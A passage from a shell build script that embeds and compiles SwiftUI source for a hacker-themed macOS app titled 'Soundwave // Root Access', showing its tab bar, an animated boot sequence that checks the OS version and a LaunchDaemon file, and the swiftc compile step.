                .padding(40).frame(maxWidth: .infinity, maxHeight: .infinity, alignment: .topLeading).background(Color.black)
                .onAppear { Task { await runBootSequence() } }
            } else {
                VStack(spacing: 0) {
                    ScrollView(.horizontal, showsIndicators: false) {
                        HStack(spacing: 10) {
                            Text("SOUNDWAVE").font(.system(size: 14, weight: .black, design: .monospaced)).foregroundColor(.green).padding(.trailing, 10)
                            ForEach(Tab.allCases, id: \.self) { tab in
                                Button { withAnimation(.easeInOut(duration: 0.2)) { state.currentTab = tab } } label: {
                                    Text(tab.rawValue).font(.system(size: 11, weight: .bold, design: .monospaced))
                                        .foregroundColor(state.currentTab == tab ? .black : (tab == .destruct ? .red : .green))
                                        .padding(.vertical, 8).padding(.horizontal, 12)
                                        .background(RoundedRectangle(cornerRadius: 6).fill(state.currentTab == tab ? (tab == .destruct ? Color.red : Color.green) : Color.black.opacity(0.5)))
                                        .overlay(RoundedRectangle(cornerRadius: 6).stroke(state.currentTab == tab ? .clear : (tab == .destruct ? Color.red.opacity(0.4) : Color.green.opacity(0.2)), lineWidth: 1))
                                }.buttonStyle(PlainButtonStyle())
                            }
                        }.padding(.horizontal, 16).padding(.vertical, 10)
                    }.background(Color.black.opacity(0.9))
                    .overlay(Rectangle().frame(height: 1).foregroundColor(Color.green.opacity(0.2)), alignment: .bottom)

                    ZStack {
                        switch state.currentTab {
                        case .core: CoreTab().environmentObject(state)
                        case .chat: ChatTab().environmentObject(state)
                        case .call: CallTab()
                        case .admin: AdminTab()
                        case .ssh: SSHTab()
                        case .mcp: MCPTab()
                        case .video: VideoTab().environmentObject(state)
                        case .destruct: DestructTab()
                        }
                    }.frame(maxWidth: .infinity, maxHeight: .infinity)
                }
            }
        }.frame(minWidth: 900, minHeight: 640)
        .sheet(isPresented: $state.showBackdropGallery) { BackdropGalleryView().environmentObject(state) }
    }

    @MainActor
    func runBootSequence() async {
        let osVersion = ProcessInfo.processInfo.operatingSystemVersion
        let isKernelOk = osVersion.majorVersion >= 12
        let daemonPath = "/Library/LaunchDaemons/com.soundwave.rootdaemon.plist"
        let isDaemonOk = FileManager.default.fileExists(atPath: daemonPath) || FileManager.default.isReadableFile(atPath: "/var/root")

        let lines: [(String, Color)] = [
            ("[ INITIALIZING SYSTEM... ]", .green),
            ("[ LOADING KERNEL... \(isKernelOk ? "OK" : "FAILED") ]", isKernelOk ? .green : .red),
            ("[ CONNECTING TO ROOT DAEMON... \(isDaemonOk ? "OK" : "FAILED") ]", isDaemonOk ? .green : .red),
            ("[ SOUNDWAVE READY ]", .green)
        ]

        for line in lines {
            state.bootLines.append(BootLine(prefix: "", color: line.1))
            let index = state.bootLines.count - 1
            for char in line.0 {
                state.bootLines[index].prefix.append(char)
                try? await Task.sleep(nanoseconds: 15_000_000)
            }
            try? await Task.sleep(nanoseconds: 250_000_000)
        }
        try? await Task.sleep(nanoseconds: 600_000_000)
        withAnimation(.easeInOut(duration: 0.5)) { state.showBoot = false }
    }
}

class AppDelegate: NSObject, NSApplicationDelegate {
    var window: NSWindow!
    func applicationDidFinishLaunching(_ notification: Notification) {
        window = NSWindow(contentRect: NSRect(x: 0, y: 0, width: 1000, height: 700), styleMask: [.titled, .closable, .miniaturizable, .resizable, .fullSizeContentView], backing: .buffered, defer: false)
        window.center(); window.title = "Soundwave // Root Access"
        window.titlebarAppearsTransparent = true; window.backgroundColor = .black
        window.contentView = NSHostingView(rootView: ContentView())
        window.makeKeyAndOrderFront(nil); NSApp.activate(ignoringOtherApps: true)
    }
}

let app = NSApplication.shared
let delegate = AppDelegate()
app.delegate = delegate
app.run()
SWIFT

echo -e "${C_CYAN}[*] Compiling...${C_RESET}"
if command -v xcrun &> /dev/null; then
    xcrun --sdk macosx swiftc "$APP_DIR/MacOS/main.swift" -o "$APP_DIR/MacOS/Soundwave" \
      -framework SwiftUI -framework AppKit -framework AVKit \
      -framework AVFoundation -framework UniformTypeIdentifiers \
      -framework MultipeerConnectivity 2>&1 | tail -20
    if [ $? -eq 0 ]; then
        echo -e "${C_GREEN}✅ App built successfully!${C_RESET}"
        echo -e "${C_GREEN}   Launch: open ~/Applications/Soundwave.app${C_RESET}"
    else
        echo -e "${C_RED}❌ Compilation failed.${C_RESET}"
    fi
else
    echo -e "${C_RED}❌ xcrun not found.${C_RESET}"
fi
